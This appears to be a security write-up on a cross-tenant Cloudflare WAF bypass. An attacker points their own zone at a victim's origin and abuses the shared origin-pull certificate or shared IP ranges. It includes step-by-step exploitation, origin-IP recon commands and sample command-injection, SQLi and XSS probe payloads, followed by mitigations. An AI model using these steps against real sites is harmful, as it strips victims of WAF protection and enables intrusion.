# Cloudflare Cross-Tenant WAF Bypass via Shared Infrastructure Trust

Severity: P2 High — WAF bypass enabling SQLi, XSS, command injection, brute force payloads
CVE: N/A (architectural trust model; rated High 7.5 by Cloudflare)
Status: No architectural fix; Cloudflare updated docs to encourage per-hostname Authenticated Origin Pulls

---

## Overview

Cloudflare's origin protection relies on shared infrastructure. Two mechanisms affected: **Authenticated Origin Pulls** and **IP Allowlisting**. Attacker creates own Cloudflare account, points domain at victim's origin IP, disables all security features, routes malicious requests through Cloudflare. Origin trusts all Cloudflare connections (not per-tenant) → attacker's traffic bypasses victim's WAF, DDoS protection, bot management, rate limiting.

Trust is per-platform, not per-tenant:
- All tenants share same published IP ranges
- Zone-level Authenticated Origin Pulls share same Cloudflare SSL client certificate
- Origin cannot distinguish legitimate-tenant traffic from attacker-tenant traffic

---

## Indicators of Vulnerability

```bash
# Confirm target is behind Cloudflare
dig +short target.example.com
curl -sI https://target.example.com | grep -i "cf-ray\|server: cloudflare"

# Cloudflare shared IP ranges
curl -s https://www.cloudflare.com/ips-v4
curl -s https://www.cloudflare.com/ips-v6

# Test direct origin connection
curl -sk "https://203.0.113.42" -H "Host: target.example.com"
```

**Finding origin IP** (primary prerequisite):
```bash
# Historical DNS, non-proxied subdomains
dig +short mail.target.example.com
dig +short direct.target.example.com

# Certificate transparency logs (crt.sh), Shodan/Censys TLS fingerprint search
# Information disclosure in HTTP headers, email headers, error pages
```

---

## Variant 1: Authenticated Origin Pull Certificate Bypass

### How It Works

Victim configures Authenticated Origin Pulls — origin requires Cloudflare SSL client cert. Flaw: same cert issued to all tenants using zone-level Authenticated Origin Pulls. Attacker enables same feature on their tenant — Cloudflare presents identical shared cert. Origin validates it, accepts connection, never evaluating victim's WAF rules.

### Exploitation

1. Discover origin IP
2. Create Cloudflare account (free tier)
3. Add domain (`attacker.example.com`), set DNS to victim's origin IP
4. SSL/TLS mode: **Full**
5. Enable **Authenticated Origin Pulls** on attacker's zone
6. Disable all WAF/protection on attacker's zone (managed ruleset, OWASP, bot management, DDoS)
7. Route attack payloads through `attacker.example.com`

### Example

```http
# Via legitimate domain — blocked by WAF
GET /?test=cat%20/etc/passwd HTTP/2
Host: target.example.com
HTTP/2 403 Forbidden
```

```http
# Via attacker's tenant — reaches origin unfiltered
GET /?test=cat%20/etc/passwd HTTP/2
Host: attacker.example.com
HTTP/2 200 OK
# Shared cert passed mTLS; victim's WAF never evaluated
```

---

## Variant 2: IP Allowlist Bypass

### How It Works

Victim restricts origin to Cloudflare IP ranges. Flaw: all tenants egress from same ranges — firewall can't distinguish tenants. Attacker's proxied traffic originates from Cloudflare egress IP, passes firewall allowlist regardless of which tenant routes it.

### Exploitation

1. Discover origin IP
2. Create Cloudflare account, add domain, set DNS to victim's origin IP
3. SSL/TLS: **Full**
4. Disable all WAF/security on attacker's zone
5. Route payloads — traffic egresses from Cloudflare IP, passes allowlist

```http
# Direct to origin — blocked (attacker IP not in ranges)
GET / HTTP/1.1
Host: target.example.com
# Connection refused

# Via attacker's tenant — passes allowlist
GET /?id=1%20UNION%20SELECT%201,2,3-- HTTP/2
Host: attacker.example.com
HTTP/2 200 OK
# Firewall allowed (Cloudflare IP); victim's WAF never evaluated
```

---

## Validation

```bash
# Verify attacker domain proxies correctly
dig +short attacker.example.com  # Cloudflare IPs expected

# Compare WAF behavior
curl -si "https://target.example.com/?x=<script>alert(1)</script>" | head -5
# Expected: HTTP/2 403

curl -si "https://attacker.example.com/?x=<script>alert(1)</script>" | head -5
# Expected: HTTP/2 200 — reaches origin unfiltered
```

With bypass: SQLi, XSS, brute force, fuzzing all reach origin unchecked.

---

## Key Takeaways

- Root cause: Cloudflare authentication mechanisms shared across all tenants — origin can't distinguish tenants
- Primary prerequisite: attacker must know origin IP (without it, no direct exploitation)
- Variant 1 mitigation: per-hostname **custom** Authenticated Origin Pull certificates (not default; requires API config)
- Variant 2 mitigation: **Cloudflare Aegis** — dedicated egress IPs scoped to single tenant (enterprise)
- Defense-in-depth: implement WAF/security at origin too; validate `Host` header to reject unexpected domains
- Same architectural pattern may affect other CDN/WAF providers with shared certificates or IP ranges
